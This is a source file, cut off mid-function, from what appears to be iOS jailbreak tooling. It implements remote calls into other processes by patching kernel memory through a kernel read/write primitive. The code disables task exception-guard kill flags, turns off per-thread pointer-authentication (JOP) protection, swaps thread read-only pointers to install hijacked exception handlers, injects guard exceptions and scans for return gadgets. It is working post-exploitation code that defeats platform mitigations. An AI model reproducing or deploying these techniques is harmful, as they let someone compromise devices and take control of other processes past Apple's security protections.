#include "../LaraKRW_prefix.h"
//
//  RemoteCall.m
//  lara
//
//
//

#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <UIKit/UIKit.h>
#import <dlfcn.h>
#import <pthread.h>
#import <stdint.h>
#include <errno.h>
#include <spawn.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>
#include <limits.h>
#include <time.h>
#include <mach-o/dyld.h>
#import <sys/mman.h>

#import "lk_RemoteCall.h"
#import "lk_privateapi.h"
#import "lk_vm.h"
#import "lk_exc.h"
#import "lk_pac.h"
#import "lk_thread.h"
#import "../lk_offsets.h"
#import "../krw_bridge.h"
#include "../offsets_profile.h"
#import "../lk_utils.h"

extern int proc_name(int pid, void *buffer, uint32_t buffersize);
extern int proc_pidpath(int pid, void *buffer, uint32_t buffersize);
extern mach_port_t bootstrap_port;
extern kern_return_t bootstrap_look_up(mach_port_t bp, const char *service_name, mach_port_t *sp);
extern kern_return_t mach_vm_deallocate(task_t task, mach_vm_address_t address, mach_vm_size_t size);

#ifndef PROC_PIDPATHINFO_MAXSIZE
#define PROC_PIDPATHINFO_MAXSIZE (4 * PATH_MAX)
#endif

@import ObjectiveC;

@interface NSUserDefaults (LaraLiveContainerRuntime)
+ (bool)isLiveProcess;
+ (NSString *)lcGuestAppId;
@end

static bool g_mig_bypass_enabled = false;
static NSString *g_rc_last_init_error = nil;

#define RC_TASK_EXC_GUARD_MP_DELIVER   0x10
#define RC_TASK_EXC_GUARD_MP_CORPSE    0x40
#define RC_TASK_EXC_GUARD_MP_FATAL     0x80
#define RC_IOS16_RESEARCH_ENABLED      1
#if DEBUG
#define RC_IOS16_DEBUG_LOG(...) do { printf(__VA_ARGS__); } while (0)
#else
#define RC_IOS16_DEBUG_LOG(...) do {} while (0)
#endif

static bool rc_is_ios16(void);
static void rc_ios16_log_return_path_thread(uint64_t thread, const char *stage);

// Signed-profile thread.machine.CpuDatap offset (0x1b8 on 24A435,
// 0x1b0 on 24A446/A14). The CPU active-thread pointer lives there; hardcoding
// it made every target thread look idle on A14/24A446.
static inline uint32_t rc_thread_cpu_offset(void) {
    uint32_t off = gProfileExtra.thread_machine_cpudatap;
    return off ? off : 0x1b8U;
}

static uint64_t rc_ios16_find_ret_gadget_near(void *symbol) {
    uint64_t center = nativestrip((uint64_t)symbol);
    if (!center) {
        return 0;
    }

    const uint32_t retInstruction = 0xd65f03c0;
    uint64_t scanPage = center & ~0x3fffULL;
    for (uint64_t off = 0; off < 0x4000; off += sizeof(uint32_t)) {
        uint64_t candidate = scanPage + off;
        uint32_t insn = *(volatile uint32_t *)(uintptr_t)candidate;
        if (insn == retInstruction) {
            return candidate;
        }
    }

    return 0;
}

static void rc_ios16_log_local_symbol_probe(const char *label, void *symbol) {
    uint64_t raw = (uint64_t)symbol;
    uint64_t stripped = nativestrip(raw);
    Dl_info info = {0};
    int hasInfo = stripped ? dladdr((void *)(uintptr_t)stripped, &info) : 0;

    RC_IOS16_DEBUG_LOG("(rc.iOS16) local-symbol %s: raw=0x%llx stripped=0x%llx image=%s image_base=%p symbol=%s symbol_addr=%p image_off=0x%llx symbol_off=0x%llx\n",
           label ? label : "(null)",
           raw,
           stripped,
           hasInfo && info.dli_fname ? info.dli_fname : "(none)",
           hasInfo ? info.dli_fbase : NULL,
           hasInfo && info.dli_sname ? info.dli_sname : "(none)",
           hasInfo ? info.dli_saddr : NULL,
           hasInfo && info.dli_fbase ? (unsigned long long)(stripped - (uint64_t)info.dli_fbase) : 0,
           hasInfo && info.dli_saddr ? (unsigned long long)(stripped - (uint64_t)info.dli_saddr) : 0);

    if (!stripped) {
        fflush(stdout);
        return;
    }

    volatile uint32_t *insn = (volatile uint32_t *)(uintptr_t)stripped;
    RC_IOS16_DEBUG_LOG("(rc.iOS16) local-symbol %s insn: [0]=0x%08x [1]=0x%08x [2]=0x%08x [3]=0x%08x [4]=0x%08x [5]=0x%08x [6]=0x%08x [7]=0x%08x\n",
           label ? label : "(null)",
           insn[0],
           insn[1],
           insn[2],
           insn[3],
           insn[4],
           insn[5],
           insn[6],
           insn[7]);
    fflush(stdout);
}

static void rc_ios16_log_local_address_probe(const char *label, uint64_t address) {
    uint64_t stripped = nativestrip(address);
    Dl_info info = {0};
    int hasInfo = stripped ? dladdr((void *)(uintptr_t)stripped, &info) : 0;

    RC_IOS16_DEBUG_LOG("(rc.iOS16) local-address %s: raw=0x%llx stripped=0x%llx image=%s image_base=%p symbol=%s symbol_addr=%p image_off=0x%llx symbol_off=0x%llx\n",
           label ? label : "(null)",
           address,
           stripped,
           hasInfo && info.dli_fname ? info.dli_fname : "(none)",
           hasInfo ? info.dli_fbase : NULL,
           hasInfo && info.dli_sname ? info.dli_sname : "(none)",
           hasInfo ? info.dli_saddr : NULL,
           hasInfo && info.dli_fbase ? (unsigned long long)(stripped - (uint64_t)info.dli_fbase) : 0,
           hasInfo && info.dli_saddr ? (unsigned long long)(stripped - (uint64_t)info.dli_saddr) : 0);

    if (hasInfo) {
        volatile uint32_t *insn = (volatile uint32_t *)(uintptr_t)stripped;
        RC_IOS16_DEBUG_LOG("(rc.iOS16) local-address %s insn: [0]=0x%08x [1]=0x%08x [2]=0x%08x [3]=0x%08x\n",
               label ? label : "(null)",
               insn[0],
               insn[1],
               insn[2],
               insn[3]);
    }
    fflush(stdout);
}

static uint64_t rc_ios16_resolve_second_unconditional_branch_target(const char *label, void *symbol) {
    uint64_t stripped = nativestrip((uint64_t)symbol);
    if (!stripped) {
        RC_IOS16_DEBUG_LOG("(rc.iOS16) branch-target %s: symbol stripped to 0\n", label ? label : "(null)");
        fflush(stdout);
        return 0;
    }

    volatile uint32_t *insn = (volatile uint32_t *)(uintptr_t)stripped;
    uint32_t branchInsn = insn[1];
    if ((branchInsn & 0xfc000000U) != 0x14000000U) {
        RC_IOS16_DEBUG_LOG("(rc.iOS16) branch-target %s: second insn is not B imm, insn=0x%08x\n",
               label ? label : "(null)",
               branchInsn);
        fflush(stdout);
        return 0;
    }

    int32_t imm26 = (int32_t)(branchInsn & 0x03ffffffU);
    if (imm26 & 0x02000000U) {
        imm26 |= (int32_t)0xfc000000U;
    }

    uint64_t branchPC = stripped + sizeof(uint32_t);
    uint64_t target = (uint64_t)((int64_t)branchPC + ((int64_t)imm26 << 2));
    RC_IOS16_DEBUG_LOG("(rc.iOS16) branch-target %s: stripped=0x%llx branch_pc=0x%llx insn=0x%08x target=0x%llx\n",
           label ? label : "(null)",
           stripped,
           branchPC,
           branchInsn,
           target);
    fflush(stdout);
    return target;
}

static BOOL rc_is_kernel_ptr(uint64_t value) {
    return ds_isvalid(value);
}

static BOOL rc_is_kernel_or_smr_ptr(uint64_t value) {
    if (!value) {
        return NO;
    }
    if (rc_is_kernel_ptr(value)) {
        return YES;
    }

    // ds_kreadsmrptr() can return compact kalloc/SMR table pointers outside
    // VM_MIN_KERNEL_ADDRESS on PAC devices; the original IPC lookup uses them.
    return lara_profile_is_kptr(value) ? YES : NO;
}

static bool rc_livecontainer_api_is_liveprocess(void) {
    return [NSUserDefaults respondsToSelector:@selector(isLiveProcess)] && [NSUserDefaults isLiveProcess];
}

static void rc_current_process_identity(char kernelName[64], char hostName[64], char guestName[64]) {
    kernelName[0] = '\0';
    hostName[0] = '\0';
    guestName[0] = '\0';

    if (proc_name(getpid(), kernelName, 64) <= 0) {
        kernelName[0] = '\0';
    }

    char hostPath[PROC_PIDPATHINFO_MAXSIZE] = {0};
    if (proc_pidpath(getpid(), hostPath, sizeof(hostPath)) > 0) {
        const char *hostBase = strrchr(hostPath, '/');
        hostBase = hostBase ? hostBase + 1 : hostPath;
        if (hostBase && hostBase[0]) {
            snprintf(hostName, 64, "%s", hostBase);
        }
    }

    char executablePath[PROC_PIDPATHINFO_MAXSIZE] = {0};
    uint32_t executablePathLength = sizeof(executablePath);
    if (_NSGetExecutablePath(executablePath, &executablePathLength) == 0) {
        const char *guestBase = strrchr(executablePath, '/');
        guestBase = guestBase ? guestBase + 1 : executablePath;
        if (guestBase && guestBase[0]) {
            snprintf(guestName, 64, "%s", guestBase);
        }
    }
}

static bool rc_name_is_liveprocess(const char *name) {
    return name && strncmp(name, "LiveProcess", 64) == 0;
}

static bool rc_livecontainer_is_actual_liveprocess(bool liveContainerRuntime) {
    if (!liveContainerRuntime) {
        return false;
    }
    if (rc_livecontainer_api_is_liveprocess()) {
        return true;
    }

    char kernelName[64] = {0};
    char hostName[64] = {0};
    char guestName[64] = {0};
    rc_current_process_identity(kernelName, hostName, guestName);
    if (rc_name_is_liveprocess(kernelName) || rc_name_is_liveprocess(hostName) || rc_name_is_liveprocess(guestName)) {
        return true;
    }

    return false;
}

static BOOL rc_disable_excguard_kill_checked(uint64_t task) {
    if (!rc_is_kernel_ptr(task) || !off_task_task_exc_guard) {
        return NO;
    }

    uint64_t addr = task + off_task_task_exc_guard;
    uint32_t before = ds_kread32(addr);

    if (before & 0xffff0000U) {
        return NO;
    }

    uint32_t after = before;
    after &= ~(RC_TASK_EXC_GUARD_MP_CORPSE | RC_TASK_EXC_GUARD_MP_FATAL);
    after |= RC_TASK_EXC_GUARD_MP_DELIVER;
    ds_kwrite32_exact(addr, after);

    uint32_t verify = ds_kread32(addr);
    if ((verify & (RC_TASK_EXC_GUARD_MP_CORPSE | RC_TASK_EXC_GUARD_MP_FATAL)) ||
        !(verify & RC_TASK_EXC_GUARD_MP_DELIVER)) {
        return NO;
    }

    return YES;
}

static uint64_t rc_task_get_ipc_port_object(uint64_t task, mach_port_t port) {
    if (!rc_is_kernel_ptr(task) || port == MACH_PORT_NULL) {
        return 0;
    }

    uint64_t itk_space = ds_kreadptr(task + off_task_itk_space);
    if (!rc_is_kernel_ptr(itk_space)) {
        return 0;
    }

    if (!sizeof_ipc_entry || !off_ipc_space_is_table) {
        return 0;
    }

    uint64_t table = ds_kreadsmrptr(itk_space + off_ipc_space_is_table);
    if (!is_pac_supported()) {
        table |= 0xFFFFFF8000000000ULL;
        table = ds_kallocarrdec(table);
    }
    if (!rc_is_kernel_or_smr_ptr(table)) {
        return 0;
    }

    uint64_t entry = table + (sizeof_ipc_entry * (port >> 8));
    if (!rc_is_kernel_or_smr_ptr(entry)) {
        return 0;
    }

    uint64_t object = ds_kreadptr(entry + off_ipc_entry_ie_object);
    if (!rc_is_kernel_ptr(object)) {
        return 0;
    }

    return object;
}

static uint64_t rc_task_get_ipc_port_kobject(uint64_t task, mach_port_t port) {
    uint64_t object = rc_task_get_ipc_port_object(task, port);
    if (!object) {
        return 0;
    }

    uint64_t kobject = ds_kreadptr(object + off_ipc_port_ip_kobject);
    if (!rc_is_kernel_ptr(kobject)) {
        return 0;
    }

    return kobject;
}

void mig_bypass_init(uint64_t kernelSlide, uint64_t migLockOff, uint64_t migSbxMsgOff, uint64_t migKernelStackLROff) {
    printf("(rc) mig bypass init stub - not implemented yet\n");
}

void mig_bypass_start(void) { }
void mig_bypass_resume(void) { }
void mig_bypass_pause(void) { }
void mig_bypass_monitor_threads(uint64_t thread1, uint64_t thread2) { }

@interface RemoteCall (Terminus)
- (int)initRemoteCallTerminusForProcess:(const char *)process useMigFilterBypass:(BOOL)useMigFilterBypass;
@end

@interface RemoteCall (iOS16)
- (BOOL)setExceptionPortOnThreadIOS16:(mach_port_t)exceptionPort forThread:(uint64_t)currThread useMigFilterBypass:(BOOL)useMigFilterBypass;
- (int)initRemoteCallForProcessIOS16:(const char *)process useMigFilterBypass:(BOOL)useMigFilterBypass;
- (BOOL)verifyIOS16ExceptionActionsForThread:(uint64_t)thread exceptionPort:(mach_port_t)exceptionPort stage:(const char *)stage;
- (BOOL)installIOS16SharedDummyExceptionActionsForThread:(uint64_t)thread exceptionPort:(mach_port_t)exceptionPort exceptionMask:(uint32_t)exceptionMask;
- (void)rememberIOS16ExceptionActionsForThreadRo:(uint64_t)threadRo originalActions:(uint64_t)actions;
- (void)restoreIOS16ExceptionActions;
- (void)restoreIOS16ExceptionActionsSkippingThreadRo:(uint64_t)skipThreadRo;
- (BOOL)preflightRemotePaciaGadgetForProcessIOS16:(const char *)process result:(NSMutableString *)result;
- (BOOL)runFirstLandingPaciaProbeWithResult:(NSMutableString *)result exceptionPort:(mach_port_t)exceptionPort exception:(excmsg *)exc thread:(uint64_t)thread firstPortAddr:(uint64_t)firstPortAddr;
@end

static int rc_same_ptr(uint64_t a, uint64_t b);

#define RC_BAD_THREAD_MAX 32
static uint64_t gRcBadThreads[RC_BAD_THREAD_MAX];
static int gRcBadThreadCount = 0;
static pthread_mutex_t gRcBadThreadLock = PTHREAD_MUTEX_INITIALIZER;
static int rc_thread_is_blacklisted(uint64_t t) {
    pthread_mutex_lock(&gRcBadThreadLock);
    int bad = 0;
    for (int i = 0; i < gRcBadThreadCount; i++) if (rc_same_ptr(gRcBadThreads[i], t)) { bad = 1; break; }
    pthread_mutex_unlock(&gRcBadThreadLock);
    return bad;
}
static void rc_thread_blacklist(uint64_t t) {
    if (!t) return;
    pthread_mutex_lock(&gRcBadThreadLock);
    for (int i = 0; i < gRcBadThreadCount; i++) if (rc_same_ptr(gRcBadThreads[i], t)) { pthread_mutex_unlock(&gRcBadThreadLock); return; }
    if (gRcBadThreadCount < RC_BAD_THREAD_MAX) gRcBadThreads[gRcBadThreadCount++] = t;
    else { memmove(&gRcBadThreads[0], &gRcBadThreads[1], sizeof(uint64_t) * (RC_BAD_THREAD_MAX - 1)); gRcBadThreads[RC_BAD_THREAD_MAX - 1] = t; }
    pthread_mutex_unlock(&gRcBadThreadLock);
    printf("(rc) blacklisted bad thread=0x%llx\n", (unsigned long long)t);
}

static bool rc_scan_tro_range(uint64_t start, uint64_t len, uint64_t needleVal,
                              uint64_t exceptionMask, uint64_t taskAddr, uint64_t currThread,
                              int iter, bool *foundAny) {
    for (uint64_t off = 0; off + 8 <= len; off += 8) {
        uint64_t v = 0;
        if (!ds_kread64_checked(start + off, &v)) continue;
        if (v != needleVal) continue;
        uint64_t swapAddr = start + off;
        uint64_t checkVal = 0, checkVal2 = 0;
        if (!ds_kread64_checked(swapAddr + 0x18ULL, &checkVal)) continue;
        if (!ds_kread64_checked(swapAddr + 0x10ULL, &checkVal2)) continue;
        printf("(rc) [iter %d] TRO candidate addr=0x%llx checkVal=0x%llx checkVal2=0x%llx (expecting 0x%llx)\n",
               iter, (unsigned long long)swapAddr, (unsigned long long)checkVal,
               (unsigned long long)checkVal2, (unsigned long long)exceptionMask);
        fflush(stdout);
        if (checkVal != exceptionMask && checkVal2 != exceptionMask) continue;
        if (foundAny) *foundAny = true;
        if (!rc_same_ptr(thread_get_task(currThread), taskAddr)) {
            printf("(rc) target thread task mismatch, skip writing\n");
            fflush(stdout);
            return false;
        }
        uint64_t tro = thread_get_t_tro(currThread);
        if (!tro || tro == needleVal) {
            printf("(rc) got empty/equal tro, skip writing\n");
            fflush(stdout);
            return false;
        }
        printf("(rc) [iter %d] TRO swap: writing target tro=0x%llx to addr=0x%llx\n",
               iter, (unsigned long long)tro, (unsigned long long)swapAddr);
        fflush(stdout);
        if (ds_kwrite64_exact(swapAddr, tro)) {
            printf("(rc) TRO swap SUCCESS!\n");
            fflush(stdout);
            return true;
        }
        printf("(rc) [iter %d] TRO swap write verify failed\n", iter);
        fflush(stdout);
        return false;
    }
    return false;
}


// ---------------------------------------------------------------------------
// Terminus-style RemoteCall session over libkrw F2 (iOS 27 / 24A435).
// Technique ported from Terminus demo/app/remotecall.m:
//   - target-thread JOP disable (thread+0x100 bit0) so exception replies use
//     the NO_PTRAUTH conversion path (no userland PAC signing);
//   - TRO swap installs the exception action via the kernel's own RO-safe path
//     (no direct thread_ro writes);
//   - guard injected via task_exc_guard MP_DELIVER + mach_exc_info + AST/CPU
//     pending_ast, all exact verified writes;
//   - clear TH_IN_MACH_EXCEPTION (thread+0xc8 bit15) before every reply;
//   - thread parked on fake LR 0x401; each call consumes the pending fault,
//     runs fn, and leaves the next return fault pending;
//   - stop() restores the original thread state (run-loop check-in),
//     resume() re-injects the guard.
// ---------------------------------------------------------------------------
static inline uint32_t rc_thread_machine_flags_off(void) {
    if (gProfileExtra.remote_call_valid && gProfileExtra.rc_thread_machine_flags) return gProfileExtra.rc_thread_machine_flags;
    uint32_t off = gProfileExtra.thread_jop_flags;
    if (!off && off_thread_machine_contextdata >= 8) off = off_thread_machine_contextdata - 8;
    return off ? off : 0x100U;
}
static inline uint32_t rc_thread_options_off(void) {
    if (gProfileExtra.remote_call_valid && gProfileExtra.rc_thread_options) return gProfileExtra.rc_thread_options;
    return off_thread_options ? off_thread_options : 0xc8U;
}
#define RC_TERM_THREAD_MACHINE_FLAGS ((uint64_t)rc_thread_machine_flags_off())
#define RC_TERM_THREAD_OPTIONS       ((uint64_t)rc_thread_options_off())
#define RC_TERM_TH_IN_MACH_EXCEPTION 0x8000ULL
#define RC_TERM_AST_MACH_EXCEPTION   0x1000ULL
#define RC_TERM_FAKE_LR              0x401ULL
#define RC_TERM_EXC_BEHAVIOR         (EXCEPTION_STATE | MACH_EXCEPTION_CODES)
#define RC_TERM_GUARD_CODE           (((uint64_t)1ULL << 61) | ((uint64_t)0x00100000ULL << 32) | 0x4141ULL)
static int g_rc_disable_synthetic_next = 0;
void rc_set_next_init_no_synthetic(int enable) { g_rc_disable_synthetic_next = enable ? 1 : 0; }

static uint64_t rc_unpac39_ptr(uint64_t v);

// Compare kernel pointers independent of wide-VA MTE tag/PAC nibble.  Raw
// pointers read from fields and normalized pointers from helpers can differ
// only in those top bits; equality checks must canonicalize both sides.
static int rc_same_ptr(uint64_t a, uint64_t b) {
    if (!a || !b) return 0;
    return lara_profile_normalize_ptr(a) == lara_profile_normalize_ptr(b);
}

static int rc_thread_belongs_to_task(uint64_t thread, uint64_t task) {
    if (!rc_is_kernel_ptr(thread) || !rc_is_kernel_ptr(task)) return 0;
    return rc_same_ptr(thread_get_task(thread), task);
}

typedef struct {
    int active;
    mach_port_t exPort;
    uint64_t thread;
    uint64_t tro;
    uint64_t task;
    arm_thread_state64_internal original;
    int haveOriginal;
    excmsg pending;
    int havePending;
    int jopSaved;
    uint64_t jopOriginal;
    // Synthetic worker-thread switch (Cyanide-style): the initial session
    // hijacks a target thread only long enough to create a suspended pthread,
    // then parks that synthetic thread and restores the original thread so
    // the target's UI/main thread is never parked for the session lifetime.
    int synthetic;
    uint64_t synthPort;          // Mach thread port name in target IPC space
    uint64_t origThread;
    uint64_t origTro;
    uint64_t origJopOriginal;
    int origJopSaved;
    int origActionsCleared;
} rc_term_session_t;

static int rc_term_task_has_thread(uint64_t task, uint64_t thread) {
    if (!rc_is_kernel_ptr(task) || !rc_is_kernel_ptr(thread)) return 0;
    uint64_t first = 0;
    if (!ds_kread64_checked(task + off_task_threads_next, &first) || !rc_is_kernel_ptr(first)) return 0;
    uint64_t scan = first;
    for (int i = 0; i < 256 && rc_is_kernel_ptr(scan); i++) {
        if (rc_same_ptr(scan, thread)) return 1;
        uint64_t next = 0;
        if (!ds_kread64_checked(scan + off_thread_task_threads_next, &next)) break;
        if (!rc_is_kernel_ptr(next) || rc_same_ptr(next, scan) || rc_same_ptr(next, task + off_task_threads_next)) break;
        scan = next;
    }
    return 0;
}

static int rc_term_snapshot_threads(uint64_t task, uint64_t *out, int max) {
    int n = 0;
    uint64_t first = 0;
    if (!ds_kread64_checked(task + off_task_threads_next, &first) || !rc_is_kernel_ptr(first)) return 0;
    uint64_t scan = first;
    for (int i = 0; i < 256 && rc_is_kernel_ptr(scan) && n < max; i++) {
        out[n++] = scan;
        uint64_t next = 0;
        if (!ds_kread64_checked(scan + off_thread_task_threads_next, &next)) break;
        if (!rc_is_kernel_ptr(next) || rc_same_ptr(next, scan) || rc_same_ptr(next, task + off_task_threads_next)) break;
        scan = next;
    }
    return n;
}

static uint64_t rc_term_find_new_thread(uint64_t task, const uint64_t *before, int nbefore) {
    uint64_t after[128];
    int na = rc_term_snapshot_threads(task, after, 128);
    for (int i = 0; i < na; i++) {
        int seen = 0;
        for (int j = 0; j < nbefore; j++) if (before[j] == after[i]) { seen = 1; break; }
        if (!seen && after[i]) return after[i];
    }
    return 0;
}

static int rc_term_task_still_alive(uint64_t task, int pid) {
    if (!rc_is_kernel_ptr(task) || pid <= 0) return 0;
    uint64_t proc = procbypid((pid_t)pid);
    if (rc_is_kernel_ptr(proc)) return rc_same_ptr(proc_task(proc), task);
    // procbypid can fail transiently when ANE kreads are under load (or after
    // the socket carrier is being torn down).  Do not treat that as "target
    // exited" and skip restoring its exception guard/action state: probe the
    // task's thread list directly instead.
    uint64_t threads[4] = {0};
    if (rc_term_snapshot_threads(task, threads, 4) > 0) {
        printf("(rc.term) procbypid(%d) unavailable; task 0x%llx still has threads, assuming alive\n",
               pid, (unsigned long long)task);
        fflush(stdout);
        return 1;
    }
    return 0;
}

static int rc_term_readbuf(uint64_t va, void *out, size_t len) {
    uint8_t *dst = (uint8_t *)out;
    while (len > 0) {
        uint64_t base = va & ~7ULL;
        uint64_t v = 0;
        if (!ds_kread64_checked(base, &v)) return -1;
        size_t off = (size_t)(va & 7ULL);
        size_t n = 8 - off;
        if (n > len) n = len;
        memcpy(dst, ((uint8_t *)&v) + off, n);
        dst += n; va += n; len -= n;
    }
    return 0;
}

static int rc_term_writebuf(uint64_t va, const void *in, size_t len) {
    const uint8_t *src = (const uint8_t *)in;
    while (len > 0) {
        uint64_t base = va & ~7ULL;
        size_t off = (size_t)(va & 7ULL);
        size_t n = 8 - off;
        if (n > len) n = len;
        uint64_t v = 0;
        if (off == 0 && n == 8) {
            memcpy(&v, src, 8);
        } else {
            if (!ds_kread64_checked(base, &v)) return -1;
            memcpy(((uint8_t *)&v) + off, src, n);
        }
        if (!ds_kwrite64_checked(base, v)) return -1;
        src += n; va += n; len -= n;
    }
    return 0;
}

#define RC_EXCGUARD_MAX 16
typedef struct { uint64_t task; int pid; uint32_t original; int refs; int pending; } rc_excguard_entry_t;
static rc_excguard_entry_t gRcExcGuard[RC_EXCGUARD_MAX];
static pthread_mutex_t gRcExcGuardLock = PTHREAD_MUTEX_INITIALIZER;

static void rc_excguard_sweep(void) {
    pthread_mutex_lock(&gRcExcGuardLock);
    for (int i = 0; i < RC_EXCGUARD_MAX; i++) {
        if (!gRcExcGuard[i].task) continue;
        int alive = rc_term_task_still_alive(gRcExcGuard[i].task, gRcExcGuard[i].pid);
        if (!alive) {
            if (gRcExcGuard[i].refs || gRcExcGuard[i].pending)
                printf("(rc.excguard) sweep dropping dead task=0x%llx pid=%d refs=%d\n",
                       (unsigned long long)gRcExcGuard[i].task, gRcExcGuard[i].pid, gRcExcGuard[i].refs);
            gRcExcGuard[i].refs = 0; gRcExcGuard[i].pending = 0; gRcExcGuard[i].task = 0;
            continue;
        }
        if (gRcExcGuard[i].refs == 0 && gRcExcGuard[i].pending) {
            ds_kwrite32_exact(gRcExcGuard[i].task + off_task_task_exc_guard, gRcExcGuard[i].original);
            uint32_t v = ds_kread32(gRcExcGuard[i].task + off_task_task_exc_guard);
            if (v == gRcExcGuard[i].original) {
                printf("(rc.excguard) sweep restored pending task=0x%llx\n", (unsigned long long)gRcExcGuard[i].task);
                gRcExcGuard[i].pending = 0; gRcExcGuard[i].task = 0;
            }
        }
    }
    pthread_mutex_unlock(&gRcExcGuardLock);
}

static BOOL rc_excguard_acquire(uint64_t task, int pid, uint32_t *origOut) {
    if (!rc_is_kernel_ptr(task) || !off_task_task_exc_guard) return NO;
    rc_excguard_sweep();
    pthread_mutex_lock(&gRcExcGuardLock);
    for (int i = 0; i < RC_EXCGUARD_MAX; i++) {
        if (gRcExcGuard[i].task && rc_same_ptr(gRcExcGuard[i].task, task) && (gRcExcGuard[i].refs || gRcExcGuard[i].pending)) {
            if (!gRcExcGuard[i].refs && gRcExcGuard[i].pending) {
                gRcExcGuard[i].pending = 0;
                gRcExcGuard[i].pid = pid;
                // Re-arm from original (pending restore failed earlier).
                uint32_t before = gRcExcGuard[i].original;
                uint32_t after = before;
                after &= ~(RC_TASK_EXC_GUARD_MP_CORPSE | RC_TASK_EXC_GUARD_MP_FATAL);
                after |= RC_TASK_EXC_GUARD_MP_DELIVER;
                ds_kwrite32_exact(task + off_task_task_exc_guard, after);
            }
            gRcExcGuard[i].refs++;
            if (origOut) *origOut = gRcExcGuard[i].original;
            pthread_mutex_unlock(&gRcExcGuardLock);
            return YES;
        }
    }
    int slot = -1;
    for (int i = 0; i < RC_EXCGUARD_MAX; i++) if (!gRcExcGuard[i].task) { slot = i; break; }
    if (slot < 0) { pthread_mutex_unlock(&gRcExcGuardLock); return NO; }
    uint32_t before = ds_kread32(task + off_task_task_exc_guard);
    if (before & 0xffff0000U) { pthread_mutex_unlock(&gRcExcGuardLock); return NO; }
    uint32_t after = before;
    after &= ~(RC_TASK_EXC_GUARD_MP_CORPSE | RC_TASK_EXC_GUARD_MP_FATAL);
    after |= RC_TASK_EXC_GUARD_MP_DELIVER;
    ds_kwrite32_exact(task + off_task_task_exc_guard, after);
    uint32_t verify = ds_kread32(task + off_task_task_exc_guard);
    if ((verify & (RC_TASK_EXC_GUARD_MP_CORPSE | RC_TASK_EXC_GUARD_MP_FATAL)) ||
        !(verify & RC_TASK_EXC_GUARD_MP_DELIVER)) {
        pthread_mutex_unlock(&gRcExcGuardLock);
        return NO;
    }
    gRcExcGuard[slot].task = task;
    gRcExcGuard[slot].pid = pid;
    gRcExcGuard[slot].original = before;
    gRcExcGuard[slot].refs = 1;
    if (origOut) *origOut = before;
    pthread_mutex_unlock(&gRcExcGuardLock);
    return YES;
}

static void rc_excguard_release(uint64_t task, int targetAlive) {
    uint32_t original = 0;
    int restore = 0;
    pthread_mutex_lock(&gRcExcGuardLock);
    for (int i = 0; i < RC_EXCGUARD_MAX; i++) {
        if (gRcExcGuard[i].refs && rc_same_ptr(gRcExcGuard[i].task, task)) {
            gRcExcGuard[i].refs--;
            if (gRcExcGuard[i].refs <= 0) {
                original = gRcExcGuard[i].original;
                gRcExcGuard[i].refs = 0;
                gRcExcGuard[i].task = 0;
                restore = targetAlive ? 1 : 0;
            }
            break;
        }
    }
    pthread_mutex_unlock(&gRcExcGuardLock);
    if (restore && off_task_task_exc_guard) {
        ds_kwrite32_exact(task + off_task_task_exc_guard, original);
        uint32_t verify = ds_kread32(task + off_task_task_exc_guard);
        if (verify != original) {
            // Keep a pending-restore entry; sweep retries while target alive.
            pthread_mutex_lock(&gRcExcGuardLock);
            for (int i = 0; i < RC_EXCGUARD_MAX; i++) {
                if (!gRcExcGuard[i].task) {
                    gRcExcGuard[i].task = task; gRcExcGuard[i].pid = 0;
                    gRcExcGuard[i].original = original; gRcExcGuard[i].refs = 0;
                    gRcExcGuard[i].pending = 1; break;
                }
            }
            pthread_mutex_unlock(&gRcExcGuardLock);
            printf("(rc.excguard) restorePending task=0x%llx (will retry)\n", (unsigned long long)task);
        }
    }
}

static int rc_term_write64_exact(uint64_t va, uint64_t val) {
    // Exact/no-readback write (bypasses socket baseline/readback) for blocked
    // helper TRO/mutex/options/task_exc_guard writes.
    return ds_kwrite64_exact(va, val) ? 0 : -1;
}

static int rc_term_kmax64(uint64_t va, uint64_t val) {
    uint64_t old = 0;
    if (!ds_kread64_checked(va, &old)) return -1;
    if (val <= old) return 0;
    return ds_kwrite64_exact(va, val) ? 0 : -1;
}

static int rc_term_clear_in_mach_exception(uint64_t thread) {
    uint64_t q = 0;
    if (!ds_kread64_checked(thread + RC_TERM_THREAD_OPTIONS, &q)) return 0;
    if (!(q & RC_TERM_TH_IN_MACH_EXCEPTION)) return 1;
    uint64_t nq = q & ~RC_TERM_TH_IN_MACH_EXCEPTION;
    if (!ds_kwrite64_exact(thread + RC_TERM_THREAD_OPTIONS, nq)) return 0;
    uint64_t q2 = 0;
    if (!ds_kread64_checked(thread + RC_TERM_THREAD_OPTIONS, &q2)) return 0;
    return !(q2 & RC_TERM_TH_IN_MACH_EXCEPTION);
}

static int rc_term_disable_user_jop_save(uint64_t thread, uint64_t *origOut, int *savedFlag) {
    uint64_t q = 0;
    if (!ds_kread64_checked(thread + RC_TERM_THREAD_MACHINE_FLAGS, &q)) {
        printf("(rc.term) jop: flags read failed thread=0x%llx\n", (unsigned long long)thread);
        return 0;
    }
    if (origOut && savedFlag && !*savedFlag) { *origOut = q; *savedFlag = 1; }
    printf("(rc.term) jop: thread=0x%llx flags_q=0x%llx flags=0x%x\n",
           (unsigned long long)thread, (unsigned long long)q, (uint32_t)q);
    if (q & 1ULL) return 1;
    if (!ds_kwrite64_exact(thread + RC_TERM_THREAD_MACHINE_FLAGS, q | 1ULL)) return 0;
    uint64_t q2 = 0;
    if (!ds_kread64_checked(thread + RC_TERM_THREAD_MACHINE_FLAGS, &q2)) return 0;
    printf("(rc.term) jop: flags_after=0x%llx ok=%d\n", (unsigned long long)q2, (int)(q2 & 1ULL));
    return (q2 & 1ULL) != 0;
}

static int rc_term_disable_user_jop(rc_term_session_t *s, uint64_t thread) {
    return rc_term_disable_user_jop_save(thread,
        s ? &s->jopOriginal : NULL, s ? &s->jopSaved : NULL);
}

static int rc_term_inject_guard(rc_term_session_t *s, uint64_t thread, uint64_t task, uint64_t guardCode) {
    (void)s;
    uint64_t gq = 0;
    if (!ds_kread64_checked(task + off_task_task_exc_guard - 4, &gq)) {
        printf("(rc.term) guard: task_exc_guard read failed\n");
        return 0;
    }
    uint32_t guard = (uint32_t)(gq >> 32);
    uint32_t newGuard = (guard | 0x10U) & ~(0x40U | 0x80U);
    if (newGuard != guard) {
        uint64_t nq = (gq & 0xffffffffULL) | ((uint64_t)newGuard << 32);
        if (!ds_kwrite64_exact(task + off_task_task_exc_guard - 4, nq)) return 0;
    }
    uint64_t osType = ((uint64_t)12ULL << 32) | 23ULL; // EXC_GUARD / OS_REASON_GUARD
